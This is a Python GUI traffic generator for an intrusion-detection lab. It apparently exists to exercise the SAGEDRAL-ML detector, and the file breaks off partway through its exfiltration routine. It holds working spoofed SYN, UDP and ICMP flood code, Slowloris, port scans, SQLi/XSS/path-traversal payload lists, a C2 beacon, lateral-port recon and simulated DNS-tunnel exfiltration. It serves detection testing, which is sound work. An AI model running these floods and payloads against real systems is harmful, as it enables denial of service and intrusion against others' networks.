#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SAGEDRAL-ML — ATTACKER CONSOLE (GUI)
====================================
Satu aplikasi lengkap (Tkinter, stdlib) untuk laptop ATTACKER (Windows) di
`ether2` MikroTik (VLAN attacker 192.168.88.0/24, gateway Linux 192.168.88.1).

Menjalankan SEMUA skenario serangan yang memang dirancang untuk diuji &
dideteksi oleh SAGEDRAL-ML, lengkap dengan "Harapan Deteksi" per skenario
(apa yang seharusnya muncul di dashboard / sagedral-ml.log) supaya sisi
defense dapat dicocokkan 1:1 dengan sisi attack.

Target default = VICTIM `192.168.20.50` (di `ether3`, VLAN victim). Semua paket
attacker->victim WAJIB melintasi sensor Linux (routing antar-VLAN di Linux) =>
diinspeksi. Lihat peskiza.md §2/§15/§16.

Skenario (ref peskiza.md §15/§16):
  S1  Traffic Normal (baseline)      -> NORMAL (tanpa alert)        [HTTP nyata]
  S2  Port Scan TERDISTRIBUSI        -> GAP F-010 (lolos, by design evasi) [spoof/probe]
  S2c Port Scan SATU SUMBER          -> PortScan HIGH -> BLOCK (SIG-002+BEH-001)
  S3  SYN Flood (banyak src palsu)   -> DDoS -> ALERT (SIG-001/BEH-005, spoof tak diblok)
  S3i ICMP Flood (satu sumber)       -> DDoS (SIG-003)
  S4  UDP Flood                      -> DDoS (BEH-005b per-dst; fix F-013)
  S5  Brute Force TERDISTRIBUSI      -> tertangkap DDoS via volume (F-014 PARTIAL)
  S5b Brute Force SATU SUMBER        -> BruteForce -> BLOCK (SIG-005/006+BEH-003)
  S6  DoS Slowloris                  -> DoS_Slowloris (ML)          [socket nyata]
  S7  Web Attack (SQLi/XSS/traversal)-> WebAttack (ML)              [HTTP nyata]
  S8  Botnet beacon C2               -> Botnet                      [HTTP nyata]
  S9  Infiltration (recon internal)  -> Infiltration                [socket nyata]
  S10 Exfiltration (upload+DNS)      -> Exfiltration                [HTTP/UDP nyata]
  S11 HTTP Flood / S12 Connect Scan / S13 Brute Force login -> DDoS / PortScan /
      BruteForce TANPA scapy (IP asli).

TAB "Kampanye Training": trafik NORMAL realistis (diam 30 dtk -> request normal
-> diam ...) diselingi serangan semua kelas selama durasi pilihan (menit..bulan).
Tiap serangan dilaporkan ke Linux sebagai jendela label (POST /api/v1/campaign/
windows, header X-Campaign-Token) -> flow terekam berlabel benar untuk training
adaptif otomatis (sagedral_ml/data/campaign.py). Token: `sudo sagedral-ml campaign token`.

CATATAN KEAMANAN: skrip spoofed memakai IP sumber PALSU acak (host asli tak
pernah jadi sumber -> tak ikut terblokir). Skenario socket/HTTP nyata (S1/S6/S7)
memakai IP asli attacker (whitelist lab -> terdeteksi tanpa diblok).

Dependensi: Python 3.8+. Skenario spoofed (S2/S2c/S3/S3i/S4/S5/S5b) butuh
`scapy` + (Windows) Npcap <https://npcap.com/>. Skenario S1/S6/S7 hanya stdlib.
Jalankan sebagai Administrator (raw socket).
"""
from __future__ import annotations

import ipaddress
import os
import queue
import random
import socket
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

import tkinter as tk
from tkinter import ttk, messagebox, scrolledtext

_THIS_DIR = os.path.dirname(os.path.abspath(__file__))
if _THIS_DIR not in sys.path:
    sys.path.insert(0, _THIS_DIR)
import ssh_diag  # noqa: E402

APP_TITLE = "SAGEDRAL-ML — Attacker Console"
DEFAULT_TARGET = "192.168.20.50"


def _apply_window_icon(win):
    """Ganti ikon default Tkinter (bulu biru) dengan ikon SAGEDRAL.
    Mencari sagedral.ico / sagedral.png di payload exe beku (PyInstaller,
    sys._MEIPASS) atau di sebelah skrip. Aman: diam bila ikon tak ada."""
    base = getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__)))
    ico = os.path.join(base, "sagedral.ico")
    png = os.path.join(base, "sagedral.png")
    try:
        if os.path.isfile(ico):
            win.iconbitmap(default=ico)
    except Exception:
        pass
    try:
        if os.path.isfile(png):
            img = tk.PhotoImage(file=png)
            win.iconphoto(True, img)
            win._icon_img = img  # tahan referensi agar tak di-GC
    except Exception:
        pass

# ---------------------------------------------------------------------------
# Scapy dimuat malas (lazy) supaya GUI tetap terbuka walau scapy belum ada.
# ---------------------------------------------------------------------------
_SCAPY = {"ok": False, "err": None, "mod": None}


def _load_scapy():
    if _SCAPY["mod"] is not None or _SCAPY["err"] is not None:
        return _SCAPY["ok"]
    try:
        from scapy.all import IP, TCP, UDP, ICMP, Raw, send, conf  # noqa
        conf.verb = 0
        _SCAPY["mod"] = {"IP": IP, "TCP": TCP, "UDP": UDP, "ICMP": ICMP,
                         "Raw": Raw, "send": send, "conf": conf}
        _SCAPY["ok"] = True
    except Exception as exc:  # pragma: no cover - environment dependent
        _SCAPY["err"] = str(exc)
        _SCAPY["ok"] = False
    return _SCAPY["ok"]


def _is_admin() -> bool:
    try:
        if os.name == "nt":
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False


TOP_100_PORTS = [
    7, 9, 13, 21, 22, 23, 25, 26, 37, 53, 79, 80, 81, 88, 106, 110, 111, 113,
    119, 135, 139, 143, 144, 179, 199, 389, 427, 443, 444, 445, 465, 513, 514,
    515, 543, 544, 548, 554, 587, 631, 646, 873, 990, 993, 995, 1025, 1026,
    1027, 1028, 1029, 1110, 1433, 1434, 1720, 1723, 1755, 1900, 2000, 2001,
    2049, 2121, 2717, 3000, 3128, 3306, 3389, 3986, 4899, 5000, 5009, 5051,
    5060, 5101, 5190, 5357, 5432, 5631, 5666, 5800, 5900, 6000, 6001, 6646,
    7070, 8000, 8008, 8009, 8080, 8081, 8443, 8888, 9100, 9999, 10000, 32768,
    49152, 49153, 49154, 49155, 49156, 49157,
]

SQLI = [
    "' OR '1'='1", "' OR 1=1--", "'; DROP TABLE users;--", "' UNION SELECT NULL,NULL--",
    "admin'--", "1' AND SLEEP(5)--", "' OR 'x'='x", "1;SELECT * FROM information_schema.tables",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "\"><svg/onload=alert(1)>",
    "javascript:alert(document.cookie)", "<body onload=alert('xss')>",
]
TRAVERSAL = [
    "../../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/../../../../boot.ini",
]
WEB_PARAMS = ["id", "q", "search", "user", "page", "file", "cat", "name"]
WEB_PATHS = ["/", "/index.php", "/login", "/admin", "/search", "/product", "/api/user"]


def _rand_spoofed_src() -> str:
    """IPv4 publik-terlihat acak; hindari RFC1918/loopback/multicast agar tidak
    bentrok dengan IP asli attacker (192.168.88.x)."""
    while True:
        a = random.randint(1, 223)
        if a in (10, 127, 169, 192):
            continue
        b = random.randint(0, 255)
        if a == 172 and 16 <= b <= 31:
            continue
        if a == 192 and b == 168:
            continue
        return f"{a}.{b}.{random.randint(0, 255)}.{random.randint(1, 254)}"


# ---------------------------------------------------------------------------
# Katalog skenario — satu sumber kebenaran untuk UI + harapan deteksi.
# field "needs_scapy": butuh scapy+Npcap. "params": kolom yang ditampilkan.
# ---------------------------------------------------------------------------
SCENARIOS = {
    "S1": {
        "name": "S1 · Traffic Normal (baseline)",
        "needs_scapy": False,
        "expect": "NORMAL — skor < 0.5, TIDAK ada alert. Membuktikan 0 false-positive "
                  "pada trafik sah (ref F-009). Kalau muncul alert di sini = FP, catat.",
        "params": {"count": ("Jumlah request HTTP", "20"),
                   "interval": ("Jeda antar-request (detik)", "1.0"),
                   "port": ("Port web victim", "80")},
    },
    "S2": {
        "name": "S2 · Port Scan TERDISTRIBUSI (src acak/probe)",
        "needs_scapy": True,
        "expect": "GAP TERDOKUMENTASI (F-010): TIDAK terdeteksi. Tiap probe pakai IP sumber "
                  "berbeda -> korelasi per-source BEH-001 tak terpicu. Ini uji evasi; "
                  "harapan = blocklist TETAP kosong. Untuk deteksi positif pakai S2c.",
        "params": {"ports": ("Ports (top100 / 1-1000 / 22,80,443)", "top100"),
                   "interval": ("Jeda antar-probe (detik)", "0.02")},
    },
    "S2c": {
        "name": "S2c · Port Scan SATU SUMBER (deteksi PortScan)",
        "needs_scapy": True,
        "expect": "PortScan HIGH -> action BLOCKED (SIG-002 + BEH-001). IP sumber (palsu tetap) "
                  "masuk nftables blocklist. Membuktikan deteksi+blocking scan terkonsentrasi "
                  "(ref F-011 ✅).",
        "params": {"src_ip": ("IP sumber palsu TETAP (jangan IP asli)", "203.0.113.77"),
                   "ports": ("Ports (top100 / 1-100)", "top100"),
                   "interval": ("Jeda antar-probe (detik)", "0.03")},
    },
    "S3": {
        "name": "S3 · SYN Flood (banyak sumber palsu)",
        "needs_scapy": True,
        "expect": "DDoS HIGH -> action ALERTED (SIG-001 + BEH-005 korelasi per-tujuan). "
                  "Sengaja TIDAK memblok: sumber palsu/acak (source_reliable=False) => "
                  "blokir IP palsu percuma. Ref F-012 ✅ (desain benar).",
        "params": {"port": ("Port target", "80"),
                   "pps": ("Paket/detik", "500"),
                   "duration": ("Durasi (detik)", "20"),
                   "src_count": ("Jumlah IP palsu unik", "1000")},
    },
    "S3i": {
        "name": "S3i · ICMP Flood (satu sumber)",
        "needs_scapy": True,
        "expect": "DDoS HIGH (SIG-003: proto ICMP, fwd_pkts>=50, pps tinggi dalam satu flow). "
                  "Pakai satu sumber agar paket masuk ke SATU flow (ICMP dst_port=0).",
        "params": {"src_ip": ("IP sumber palsu TETAP", "198.51.100.23"),
                   "pps": ("Paket/detik", "300"),
                   "duration": ("Durasi (detik)", "15")},
    },
    "S4": {
        "name": "S4 · UDP Flood",
        "needs_scapy": True,
        "expect": "DDoS (BEH-005b korelasi volume semua-protokol per-tujuan, perbaikan F-013). "
                  "Verifikasi live ulang: harusnya kini ALERTED (sebelumnya lolos).",
        "params": {"port": ("Port UDP target", "53"),
                   "pps": ("Paket/detik", "600"),
                   "duration": ("Durasi (detik)", "15"),
                   "payload": ("Ukuran payload (byte)", "64")},
    },
    "S5": {
        "name": "S5 · Brute Force TERDISTRIBUSI (src acak)",
        "needs_scapy": True,
        "expect": "PARTIAL (F-014): klasifikasi BruteForce MELESET (BEH-003 per-source tak "
                  "terpicu karena src acak), TAPI volume -> tertangkap sebagai DDoS (ALERTED). "
                  "Untuk klasifikasi BruteForce yang benar pakai S5b.",
        "params": {"ports": ("Port auth (22,3389,8080)", "22,3389,8080"),
                   "attempts": ("Percobaan per-port", "200"),
                   "duration": ("Durasi maks (detik)", "20")},
    },
    "S5b": {
        "name": "S5b · Brute Force SATU SUMBER (deteksi BruteForce)",
        "needs_scapy": True,
        "expect": "BruteForce -> action BLOCKED (SIG-005 SSH / SIG-006 RDP + BEH-003 korelasi "
                  ">=15 flow ke port auth dari satu sumber). IP sumber palsu tetap masuk blocklist.",
        "params": {"src_ip": ("IP sumber palsu TETAP", "203.0.113.90"),
                   "ports": ("Port auth (22,3389)", "22,3389"),
                   "attempts": ("Percobaan per-port", "60"),
                   "duration": ("Durasi maks (detik)", "20")},
    },
    "S6": {
        "name": "S6 · DoS Slowloris (socket nyata)",
        "needs_scapy": False,
        "expect": "DoS_Slowloris (ML). Banyak koneksi half-open, header dicicil, tak pernah "
                  "selesai. Butuh VICTIM threaded (victim_gui.py). Catatan F-017: flow slow-held "
                  "mungkin jarang di-emit live -> deteksi bisa lemah; amati sagedral-ml.log.",
        "params": {"port": ("Port web victim", "80"),
                   "connections": ("Jumlah koneksi", "200"),
                   "duration": ("Durasi jaga koneksi (detik)", "40"),
                   "interval": ("Jeda trickle header (detik)", "10")},
    },
    "S7": {
        "name": "S7 · Web Attack (SQLi/XSS/traversal, HTTP nyata)",
        "needs_scapy": False,
        "expect": "WebAttack (ML). Request HTTP nyata berisi payload SQLi/XSS/path-traversal "
                  "ke victim. Tidak meng-exploit apa pun (victim = server statis lab).",
        "params": {"port": ("Port web victim", "80"),
                   "requests": ("Jumlah request", "300"),
                   "interval": ("Jeda antar-request (detik)", "0.05")},
    },
    "S8": {
        "name": "S8 · Botnet beacon C2 (HTTP nyata)",
        "needs_scapy": False,
        "expect": "Botnet. Bot 'menelepon' C2 secara berkala (interval tetap + jitter kecil): "
                  "GET /gate.php?id=..&cmd=poll lalu POST hasil kecil. Pola periodik, payload "
                  "kecil, banyak flow pendek berulang ke satu tujuan.",
        "params": {"port": ("Port C2 (victim)", "80"),
                   "duration": ("Durasi (detik)", "120"),
                   "interval": ("Interval beacon (detik)", "5"),
                   "jitter": ("Jitter (detik)", "1")},
    },
    "S9": {
        "name": "S9 · Infiltration (recon internal, socket nyata)",
        "needs_scapy": False,
        "expect": "Infiltration. Host 'terkompromi' menjelajah jaringan internal: unduh payload "
                  "dari victim, lalu probe TCP pelan ke port lateral (445/139/135/3389/22/5985) "
                  "di subnet victim. Low-and-slow, banyak tujuan.",
        "params": {"subnet": ("Subnet internal (CIDR)", "192.168.20.0/24"),
                   "duration": ("Durasi (detik)", "120"),
                   "interval": ("Jeda antar-probe (detik)", "0.2")},
    },
    "S10": {
        "name": "S10 · Exfiltration (upload besar + DNS tunnel)",
        "needs_scapy": False,
        "expect": "Exfiltration. Data keluar dalam jumlah besar: HTTP POST potongan 60 KB "
                  "berulang ke /upload + query UDP:53 ber-subdomain base32 panjang (DNS tunnel). "
                  "Rasio byte keluar >> masuk.",
        "params": {"port": ("Port HTTP (victim)", "80"),
                   "duration": ("Durasi (detik)", "120"),
                   "chunk_kb": ("Ukuran potongan (KB)", "60"),
                   "interval": ("Jeda antar-upload (detik)", "0.5")},
    },
    "S11": {
        "name": "S11 · HTTP Flood (socket nyata, tanpa scapy)",
        "needs_scapy": False,
        "expect": "DDoS (volume). Banyak koneksi HTTP singkat paralel ke victim dari IP asli. "
                  "Varian DDoS yang tidak butuh Npcap.",
        "params": {"port": ("Port web victim", "80"),
                   "duration": ("Durasi (detik)", "60"),
                   "threads": ("Thread paralel", "20")},
    },
    "S12": {
        "name": "S12 · Connect Scan (socket nyata, tanpa scapy)",
        "needs_scapy": False,
        "expect": "PortScan. TCP connect() ke banyak port dari IP asli (3-way handshake penuh "
                  "atau RST). Varian PortScan yang tidak butuh Npcap.",
        "params": {"ports": ("Ports (top100 / 1-1024)", "1-1024"),
                   "interval": ("Jeda antar-port (detik)", "0.01")},
    },
    "S13": {
        "name": "S13 · Brute Force login HTTP (socket nyata)",
        "needs_scapy": False,
        "expect": "BruteForce. POST /login berulang dengan user/password berganti dari IP asli. "
                  "Varian BruteForce yang tidak butuh Npcap.",
        "params": {"port": ("Port web victim", "80"),
                   "duration": ("Durasi (detik)", "60"),
                   "interval": ("Jeda antar-percobaan (detik)", "0.1")},
    },
}

SCENARIO_ORDER = ["S1", "S2", "S2c", "S3", "S3i", "S4", "S5", "S5b", "S6", "S7",
                  "S8", "S9", "S10", "S11", "S12", "S13"]

# Kelas training per skenario (9 kelas SAGEDRAL-ML). "spoofed": sumber acak
# palsu -> label lewat target; "fixed_src": param IP palsu tetap.
SCENARIO_LABEL = {
    "S1": ("NORMAL", False, None),
    "S2": ("PortScan", True, None), "S2c": ("PortScan", False, "src_ip"),
    "S3": ("DDoS", True, None), "S3i": ("DDoS", False, "src_ip"), "S4": ("DDoS", True, None),
    "S5": ("BruteForce", True, None), "S5b": ("BruteForce", False, "src_ip"),
    "S6": ("DoS_Slowloris", False, None), "S7": ("WebAttack", False, None),
    "S8": ("Botnet", False, None), "S9": ("Infiltration", False, None),
    "S10": ("Exfiltration", False, None), "S11": ("DDoS", False, None),
    "S12": ("PortScan", False, None), "S13": ("BruteForce", False, None),
}
# Skenario yang dipakai kampanye per kelas (varian scapy dipakai bila tersedia).
CLASS_SCENARIOS = {
    "DDoS": {"scapy": ["S3", "S3i", "S4", "S11"], "plain": ["S11"]},
    "PortScan": {"scapy": ["S2c", "S2", "S12"], "plain": ["S12"]},
    "BruteForce": {"scapy": ["S5b", "S5", "S13"], "plain": ["S13"]},
    "DoS_Slowloris": {"scapy": ["S6"], "plain": ["S6"]},
    "WebAttack": {"scapy": ["S7"], "plain": ["S7"]},
    "Botnet": {"scapy": ["S8"], "plain": ["S8"]},
    "Infiltration": {"scapy": ["S9"], "plain": ["S9"]},
    "Exfiltration": {"scapy": ["S10"], "plain": ["S10"]},
}
ATTACK_CLASSES = list(CLASS_SCENARIOS)


def _parse_ports(spec: str):
    spec = (spec or "").strip().lower()
    if spec == "top100":
        return TOP_100_PORTS
    out = []
    for part in spec.split(","):
        part = part.strip()
        if not part:
            continue
        if "-" in part:
            lo, hi = part.split("-", 1)
            out.extend(range(int(lo), int(hi) + 1))
        else:
            out.append(int(part))
    return sorted(set(out))


# ---------------------------------------------------------------------------
# Implementasi serangan. Semua menerima (ctx) dengan: target, params, log(), stop()
# ---------------------------------------------------------------------------
class StopSignal(Exception):
    pass


class RunCtx:
    def __init__(self, target, params, log_fn, stop_event):
        self.target = target
        self.params = params
        self._log = log_fn
        self._stop = stop_event

    def log(self, msg=""):
        self._log(msg)

    def check_stop(self):
        if self._stop.is_set():
            raise StopSignal()

    def sleep(self, seconds):
        # tidur yang responsif terhadap Stop
        end = time.time() + max(0.0, seconds)
        while time.time() < end:
            self.check_stop()
            time.sleep(max(0.0, min(0.05, end - time.time())))


def run_normal(ctx: RunCtx):
    n = int(ctx.params["count"])
    interval = float(ctx.params["interval"])
    port = int(ctx.params["port"])
    url = f"http://{ctx.target}:{port}/"
    ctx.log(f"[S1] {n}x HTTP GET -> {url} (IP asli attacker, harus NORMAL)")
    ok = 0
    for i in range(n):
        ctx.check_stop()
        try:
            with urllib.request.urlopen(url, timeout=4) as r:
                r.read(256)
                ok += 1
        except Exception as exc:
            ctx.log(f"  [!] request {i + 1} gagal: {exc}")
        if (i + 1) % 5 == 0:
            ctx.log(f"  [+] {ok}/{i + 1} sukses")
        ctx.sleep(interval)
    ctx.log(f"[DONE] {ok}/{n} GET sukses. Harapan: 0 alert (NORMAL).")


def _scapy():
    if not _load_scapy():
        raise RuntimeError(
            "scapy/Npcap tidak tersedia: " + str(_SCAPY["err"]) +
            "\n  pip install scapy  (+ Npcap: https://npcap.com/)")
    return _SCAPY["mod"]


def run_portscan(ctx: RunCtx, single_src=False):
    s = _scapy()
    IP, TCP, send = s["IP"], s["TCP"], s["send"]
    ports = _parse_ports(ctx.params["ports"])
    interval = float(ctx.params["interval"])
    fixed_src = ctx.params.get("src_ip") if single_src else None
    ctx.log("=" * 64)
    ctx.log(f"PORT SCAN -> {ctx.target} | {len(ports)} port | jeda {interval}s")
    ctx.log(f"SUMBER: {'TETAP ' + fixed_src if fixed_src else 'ACAK per-probe (evasi)'}")
    ctx.log("=" * 64)
    sent = 0
    for port in ports:
        ctx.check_stop()
        src = fixed_src or _rand_spoofed_src()
        pkt = IP(src=src, dst=ctx.target) / TCP(
            sport=random.randint(1024, 65535), dport=port, flags="S",
            seq=random.randint(1000, 0xFFFFFFFF), window=65535)
        send(pkt, verbose=0)
        sent += 1
        if sent % 20 == 0:
            ctx.log(f"  [+] {sent}/{len(ports)} probe | dport={port} src={src}")
        ctx.sleep(interval)
    ctx.log(f"[DONE] {sent} SYN probe terkirim.")


def run_syn_flood(ctx: RunCtx):
    s = _scapy()
    IP, TCP, send = s["IP"], s["TCP"], s["send"]
    port = int(ctx.params["port"])
    pps = int(ctx.params["pps"])
    duration = int(ctx.params["duration"])
    src_count = int(ctx.params["src_count"])
    pool = [_rand_spoofed_src() for _ in range(src_count)]
    ctx.log("=" * 64)
    ctx.log(f"SYN FLOOD -> {ctx.target}:{port} | ~{pps} pps | {duration}s | {src_count} src palsu")
    ctx.log("=" * 64)
    interval = 1.0 / max(pps, 1)
    end = time.time() + duration
    sent = 0
    last = time.time()
    while time.time() < end:
        ctx.check_stop()
        src = random.choice(pool)
        pkt = IP(src=src, dst=ctx.target) / TCP(
            sport=random.randint(1024, 65535), dport=port, flags="S",
            seq=random.randint(1000, 0xFFFFFFFF), window=65535)
        send(pkt, verbose=0)
        sent += 1
        if time.time() - last >= 2.0:
            ctx.log(f"  [+] {sent} SYN terkirim | src~{src}")
            last = time.time()
        time.sleep(interval)
    ctx.log(f"[DONE] {sent} SYN terkirim (DDoS).")


def run_icmp_flood(ctx: RunCtx):
    s = _scapy()
    IP, ICMP, send = s["IP"], s["ICMP"], s["send"]
    src = ctx.params["src_ip"]
    pps = int(ctx.params["pps"])
    duration = int(ctx.params["duration"])
    ctx.log("=" * 64)
    ctx.log(f"ICMP FLOOD -> {ctx.target} | src TETAP {src} | ~{pps} pps | {duration}s")
    ctx.log("=" * 64)
    interval = 1.0 / max(pps, 1)
    end = time.time() + duration
    sent = 0
    last = time.time()
    while time.time() < end:
        ctx.check_stop()
        pkt = IP(src=src, dst=ctx.target) / ICMP()
        send(pkt, verbose=0)
        sent += 1
        if time.time() - last >= 2.0:
            ctx.log(f"  [+] {sent} echo-request terkirim")
            last = time.time()
        time.sleep(interval)
    ctx.log(f"[DONE] {sent} ICMP terkirim (SIG-003).")


def run_udp_flood(ctx: RunCtx):
    s = _scapy()
    IP, UDP, Raw, send = s["IP"], s["UDP"], s["Raw"], s["send"]
    port = int(ctx.params["port"])
    pps = int(ctx.params["pps"])
    duration = int(ctx.params["duration"])
    plen = int(ctx.params["payload"])
    pool = [_rand_spoofed_src() for _ in range(500)]
    ctx.log("=" * 64)
    ctx.log(f"UDP FLOOD -> {ctx.target}:{port}/udp | ~{pps} pps | {duration}s | payload {plen}B")
    ctx.log("=" * 64)
    interval = 1.0 / max(pps, 1)
    end = time.time() + duration
    sent = 0
    last = time.time()
    while time.time() < end:
        ctx.check_stop()
        src = random.choice(pool)
        payload = bytes(random.getrandbits(8) for _ in range(plen))
        pkt = IP(src=src, dst=ctx.target) / UDP(
            sport=random.randint(1024, 65535), dport=port) / Raw(load=payload)
        send(pkt, verbose=0)
        sent += 1
        if time.time() - last >= 2.0:
            ctx.log(f"  [+] {sent} UDP terkirim | src~{src}")
            last = time.time()
        time.sleep(interval)
    ctx.log(f"[DONE] {sent} UDP terkirim.")


def run_brute_force(ctx: RunCtx, single_src=False):
    s = _scapy()
    IP, TCP, send = s["IP"], s["TCP"], s["send"]
    ports = _parse_ports(ctx.params["ports"])
    attempts = int(ctx.params["attempts"])
    duration = int(ctx.params["duration"])
    fixed_src = ctx.params.get("src_ip") if single_src else None
    ctx.log("=" * 64)
    ctx.log(f"BRUTE FORCE (signature) -> {ctx.target}:{ports} | {attempts}/port | maks {duration}s")
    ctx.log(f"SUMBER: {'TETAP ' + fixed_src if fixed_src else 'ACAK per-percobaan'}")
    ctx.log("[!] Hanya SIGNATURE jaringan brute force; tidak ada tebak-password.")
    ctx.log("=" * 64)
    end = time.time() + duration
    sent = 0
    last = time.time()
    for port in ports:
        for _ in range(attempts):
            ctx.check_stop()
            if time.time() >= end:
                break
            src = fixed_src or _rand_spoofed_src()
            sport = random.randint(1024, 65535)
            seq0 = random.randint(1000, 0xFFFFFFFF)
            send(IP(src=src, dst=ctx.target) / TCP(sport=sport, dport=port,
                 flags="S", seq=seq0, window=65535), verbose=0)
            send(IP(src=src, dst=ctx.target) / TCP(sport=sport, dport=port,
                 flags="R", seq=seq0 + 1, window=0), verbose=0)
            sent += 2
            if time.time() - last >= 2.0:
                ctx.log(f"  [+] port {port}: ~{sent} paket | src={src}")
                last = time.time()
            time.sleep(random.uniform(0.005, 0.03))
        if time.time() >= end:
            break
    ctx.log(f"[DONE] {sent} paket (signature brute force).")


def run_slowloris(ctx: RunCtx):
    port = int(ctx.params["port"])
    connections = int(ctx.params["connections"])
    duration = int(ctx.params["duration"])
    interval = float(ctx.params["interval"])
    ctx.log("=" * 64)
    ctx.log(f"SLOWLORIS -> {ctx.target}:{port} | {connections} koneksi | {duration}s (IP asli)")
    ctx.log("=" * 64)
    socks = []
    for i in range(connections):
        ctx.check_stop()
        try:
            sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sk.settimeout(4)
            sk.connect((ctx.target, port))
            sk.send(f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\n".encode())
            sk.send(f"Host: {ctx.target}\r\n".encode())
            sk.send(b"User-Agent: Mozilla/5.0 (slowloris-lab)\r\n")
            socks.append(sk)
        except OSError:
            pass
        if (i + 1) % 50 == 0:
            ctx.log(f"  [+] {len(socks)} koneksi terbuka")
    ctx.log(f"[+] {len(socks)} koneksi half-open; menjaga hidup {duration}s...")
    end = time.time() + duration
    try:
        while time.time() < end and socks:
            ctx.check_stop()
            alive = []
            for sk in socks:
                try:
                    sk.send(f"X-a{random.randint(0, 9999)}: {random.randint(0, 9999)}\r\n".encode())
                    alive.append(sk)
                except OSError:
                    pass
            socks = alive
            ctx.log(f"  [~] {len(socks)} koneksi masih hidup")
            ctx.sleep(interval)
    finally:
        for sk in socks:
            try:
                sk.close()
            except OSError:
                pass
    ctx.log("[DONE] Slowloris selesai (harapan: DoS_Slowloris).")


def run_webattack(ctx: RunCtx):
    port = int(ctx.params["port"])
    n = int(ctx.params["requests"])
    interval = float(ctx.params["interval"])
    ctx.log("=" * 64)
    ctx.log(f"WEB ATTACK -> {ctx.target}:{port} | {n} request SQLi/XSS/traversal (IP asli)")
    ctx.log("=" * 64)
    pool = SQLI + XSS + TRAVERSAL
    sent = 0
    for i in range(n):
        ctx.check_stop()
        payload = random.choice(pool)
        uri = f"{random.choice(WEB_PATHS)}?{random.choice(WEB_PARAMS)}=" + urllib.parse.quote(payload)
        try:
            sk = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sk.settimeout(3)
            sk.connect((ctx.target, port))
            req = (f"GET {uri} HTTP/1.1\r\nHost: {ctx.target}\r\n"
                   f"User-Agent: sqlmap/1.0 (web-attack-lab)\r\n"
                   f"Referer: {uri}\r\nConnection: close\r\n\r\n")
            sk.send(req.encode())
            sk.recv(256)
            sk.close()
            sent += 1
        except OSError:
            pass
        if (i + 1) % 50 == 0:
            ctx.log(f"  [+] {sent}/{n} request terkirim")
        ctx.sleep(interval)
    ctx.log(f"[DONE] {sent} request web-attack (harapan: WebAttack).")


def _http(ctx, method, path, port, body=None, headers=None, timeout=4, read=4096):
    """Satu request HTTP lewat socket (stdlib); kembalikan status atau None."""
    try:
        sk = socket.create_connection((ctx.target, port), timeout=timeout)
        payload = body or b""
        head = [f"{method} {path} HTTP/1.1", f"Host: {ctx.target}", "Connection: close"]
        for key, value in (headers or {}).items():
            head.append(f"{key}: {value}")
        if payload:
            head.append(f"Content-Length: {len(payload)}")
        sk.sendall(("\r\n".join(head) + "\r\n\r\n").encode() + payload)
        data = sk.recv(read)
        sk.close()
        line = data.split(b"\r\n", 1)[0].split()
        return int(line[1]) if len(line) > 1 and line[1].isdigit() else 0
    except (OSError, ValueError):
        return None


def run_botnet(ctx: RunCtx):
    port = int(ctx.params["port"])
    duration = float(ctx.params["duration"])
    interval = float(ctx.params["interval"])
    jitter = float(ctx.params["jitter"])
    bot = f"bot-{random.randint(1000, 9999)}"
    ctx.log("=" * 64)
    ctx.log(f"BOTNET BEACON -> {ctx.target}:{port} | tiap {interval}s ±{jitter} | id {bot} | {duration:.0f}s")
    ctx.log("=" * 64)
    end, n = time.time() + duration, 0
    while time.time() < end:
        ctx.check_stop()
        _http(ctx, "GET", f"/gate.php?id={bot}&cmd=poll&v=2.{random.randint(0, 9)}", port,
              headers={"User-Agent": "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)"})
        if random.random() < 0.4:  # kirim "hasil perintah" kecil
            result = os.urandom(random.randint(64, 512)).hex().encode()
            _http(ctx, "POST", f"/gate.php?id={bot}&cmd=result", port, body=result,
                  headers={"Content-Type": "application/octet-stream"})
        n += 1
        if n % 10 == 0:
            ctx.log(f"  [+] {n} beacon")
        ctx.sleep(max(0.2, interval + random.uniform(-jitter, jitter)))
    ctx.log(f"[DONE] {n} beacon C2 (harapan: Botnet).")


LATERAL_PORTS = [445, 139, 135, 3389, 22, 5985, 5986, 1433, 3306, 23, 21]


def run_infiltration(ctx: RunCtx):
    net = ipaddress.ip_network(ctx.params["subnet"], strict=False)
    duration = float(ctx.params["duration"])
    interval = float(ctx.params["interval"])
    ctx.log("=" * 64)
    ctx.log(f"INFILTRATION -> foothold {ctx.target}, recon {net} | {duration:.0f}s")
    ctx.log("=" * 64)
    status = _http(ctx, "GET", "/update/payload.bin", 80, read=65536,
                   headers={"User-Agent": "Microsoft-CryptoAPI/10.0"})
    ctx.log(f"  [i] unduh 'payload' dari {ctx.target}: status {status}")
    hosts = [str(h) for h in net.hosts()][:254]
    end, probes = time.time() + duration, 0
    while time.time() < end:
        random.shuffle(hosts)
        for host in hosts:
            for port in random.sample(LATERAL_PORTS, 3):
                ctx.check_stop()
                if time.time() >= end:
                    break
                try:
                    sk = socket.create_connection((host, port), timeout=0.4)
                    sk.close()
                except OSError:
                    pass
                probes += 1
                if probes % 50 == 0:
                    ctx.log(f"  [+] {probes} probe lateral (terakhir {host}:{port})")
                ctx.sleep(interval)
            if time.time() >= end:
                break
    ctx.log(f"[DONE] {probes} probe recon internal (harapan: Infiltration).")


def run_exfiltration(ctx: RunCtx):
    port = int(ctx.params["port"])
    duration = float(ctx.params["duration"])
    chunk = max(1, int(ctx.params["chunk_kb"])) * 1024
    interval = float(ctx.params["interval"])
    ctx.log("=" * 64)
    ctx.log(f"EXFILTRATION -> {ctx.target} | POST {chunk // 1024} KB + DNS tunnel | {duration:.0f}s")
    ctx.log("=" * 64)
    import base64
    end, sent, uploads, queries = time.time() + duration, 0, 0, 0
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        while time.time() < end:
            ctx.check_stop()
            data = os.urandom(min(chunk, 60 * 1024))
            if _http(ctx, "POST", f"/upload?f=doc{uploads}.zip", port, body=data,
                     headers={"Content-Type": "application/zip"}) is not None:
                sent += len(data)
            uploads += 1
